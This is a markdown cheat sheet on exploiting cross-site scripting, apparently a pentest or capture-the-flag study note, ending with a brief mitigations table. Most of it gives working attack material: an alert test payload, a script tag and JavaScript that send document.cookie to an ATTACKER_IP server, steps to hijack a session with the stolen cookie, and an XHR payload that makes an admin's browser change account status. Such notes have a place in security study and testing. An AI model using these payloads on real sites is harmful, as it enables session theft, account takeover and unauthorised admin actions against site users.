# XSS — Cross-Site Scripting

Tags: `#xss` `#web`

---

## 1. Confirm Vulnerability

```html
<script>alert("XSS")</script>
```

If an alert appears → input is not sanitized → XSS confirmed.

---

## 2. Cookie Theft (Non-HttpOnly Cookies)

Classic technique to demonstrate XSS impact when cookies are accessible via JavaScript.

### Step 1 — Start HTTP server on attacker machine

```bash
python3 -m http.server 80
```

### Step 2 — Inject payload that loads external script

```html
<script src="http://ATTACKER_IP/script.js"></script>
```

### Step 3 — Contents of `script.js`

```js
var request = new XMLHttpRequest();
request.open('GET', 'http://ATTACKER_IP/?cookie=' + document.cookie);
request.send();
```

### Expected result on attacker's server

```
GET /?cookie=PHPSESSID=abc123...
```

---

## 3. Session Hijacking with Stolen Cookie

1. Open browser DevTools (`Ctrl+Shift+C`)
2. Go to: **Application → Storage → Cookies**
3. Replace the session cookie value with the stolen one
4. Refresh the page

### Limitations to be aware of

- Single-session-per-user restrictions
- Session binding to IP or User-Agent
- Session rotation on activity
- Concurrent session detection

---

## 4. Perform Admin Actions (No Cookie Needed)

When cookie theft is not viable, use XSS to make the admin's browser perform authenticated actions on your behalf.

```js
var request = new XMLHttpRequest();
request.open('GET', 'http://TARGET/admin/admin.php?id=11&status=active');
request.send();
```

When an admin loads the page with this payload:
1. Their browser executes the JavaScript
2. The request fires using **their authenticated session**
3. The action executes with admin privileges

---

## Exploitation Flow

```
1. Confirm XSS
2. Check if cookie is accessible (not HttpOnly)
3. Yes → attempt session hijacking
4. No → use XSS for authenticated requests
5. Escalate: steal other users' cookies, impersonate admin
```

---

## Quick Reference

| Goal | Technique |
|---|---|
| Confirm XSS | `<script>alert(1)</script>` |
| Steal cookies | `document.cookie` + exfiltration |
| Hijack session | Replace cookie manually in DevTools |
| Execute as admin | XHR/Fetch with admin's session |

---

## Mitigations

| Attack | Mitigation |
|---|---|
| Cookie theft | `HttpOnly` flag on cookies |
| Authenticated requests | CSRF tokens, `SameSite` cookie attribute |
| General XSS | Input sanitization, Content Security Policy (CSP) |
